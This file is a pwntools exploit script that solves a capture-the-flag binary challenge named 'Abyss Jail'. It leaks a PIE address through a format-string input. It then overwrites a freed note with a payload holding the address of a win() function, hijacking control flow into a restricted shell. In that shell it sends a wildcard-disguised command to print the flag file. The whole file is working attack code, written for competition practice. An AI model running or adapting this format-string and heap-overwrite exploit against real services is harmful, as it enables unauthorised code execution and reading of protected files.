#!/usr/bin/env python3
from pwn import *
import re
import argparse

context.binary = ELF("/root/abyss_jail_probset/challenge/dist/abyss_jail", checksec=False)
context.log_level = "info"

LEAK_LIST_LEN = 120
LEAK_INDEX = 84
LEAK_TO_BASE = 0x1780
NOTE_MAGIC = 0x1337C0DEFEEDBABE
FLAG_RE = re.compile(rb"RAMADHANCTF\{[^}\n]+\}")


def menu(io, choice: int):
    io.recvuntil(b"> ")
    io.sendline(str(choice).encode())


def create(io, idx: int, data: bytes):
    menu(io, 1)
    io.recvuntil(b"index:")
    io.sendline(str(idx).encode())
    io.recvuntil(b"content:")
    io.send(data)


def edit(io, idx: int, data: bytes):
    menu(io, 2)
    io.recvuntil(b"index:")
    io.sendline(str(idx).encode())
    io.recvuntil(b"new content:")
    io.send(data)


def delete(io, idx: int):
    menu(io, 3)
    io.recvuntil(b"index:")
    io.sendline(str(idx).encode())


def show(io, idx: int):
    menu(io, 4)
    io.recvuntil(b"index:")
    io.sendline(str(idx).encode())


def leak_pie(io):
    io.recvuntil(b"nickname:")
    fmt = b".".join([b"%p"] * LEAK_LIST_LEN)
    io.sendline(fmt)

    banner = io.recvuntil(b"1. new")
    if b"hello," not in banner:
        raise ValueError("unexpected banner format (missing hello)")

    tail = banner.split(b"hello,", 1)[1]
    leak_line = None
    for line in tail.splitlines():
        s = line.strip()
        if s and b"0x" in s:
            leak_line = s
            break
    if leak_line is None:
        raise ValueError("could not locate leak line in banner")

    leaks = leak_line.split(b".")

    if len(leaks) < LEAK_INDEX:
        raise ValueError(f"not enough leaks: got {len(leaks)}")

    ptr_raw = leaks[LEAK_INDEX - 1]
    if ptr_raw == b"(nil)" or not ptr_raw.startswith(b"0x"):
        raise ValueError(f"bad PIE leak at index {LEAK_INDEX}: {ptr_raw!r}")

    ret_leak = int(ptr_raw, 16)
    pie_base = ret_leak - LEAK_TO_BASE

    log.info(f"leak[{LEAK_INDEX}] = {ptr_raw.decode()}")
    log.info(f"PIE base = {hex(pie_base)}")
    return pie_base


def exploit(io):
    pie_base = leak_pie(io)
    win = pie_base + context.binary.symbols["win"]
    log.info(f"win = {hex(win)}")

    create(io, 0, b"A\n")
    delete(io, 0)

    payload = b"X" * 0x40 + p64(win) + p64(NOTE_MAGIC) + b"\n"
    edit(io, 0, payload)
    show(io, 0)

    out = io.recvrepeat(1.0)
    if b"interactive terminal required" in out:
        log.failure("Control-flow hijack berhasil, tapi target tidak menyediakan TTY.")
        return None

    if b"jail$ " not in out:
        out += io.recvuntil(b"jail$ ", timeout=2)

    io.sendline(b'echo "$(<fla?.tx?)"')
    resp = io.recvuntil(b"jail$ ", timeout=2)

    m = FLAG_RE.search(resp)
    if m:
        flag = m.group(0).decode()
        log.success(f"flag: {flag}")
        return flag

    log.failure("Flag tidak ditemukan. Output terakhir:")
    log.info(resp.decode("latin-1", errors="ignore"))
    return None


def main():
    parser = argparse.ArgumentParser(description="Solver intended for Abyss Jail")
    parser.add_argument("host", nargs="?", default="127.0.0.1")
    parser.add_argument("port", nargs="?", type=int, default=342)
    parser.add_argument("--local", action="store_true", help="run local process instead of remote")
    args = parser.parse_args()

    if args.local:
        io = process(context.binary.path, cwd="/root/abyss_jail_probset/challenge/dist", stdin=PIPE, stdout=PIPE, stderr=PIPE)
    else:
        io = remote(args.host, args.port)

    try:
        exploit(io)
    finally:
        io.close()


if __name__ == "__main__":
    main()
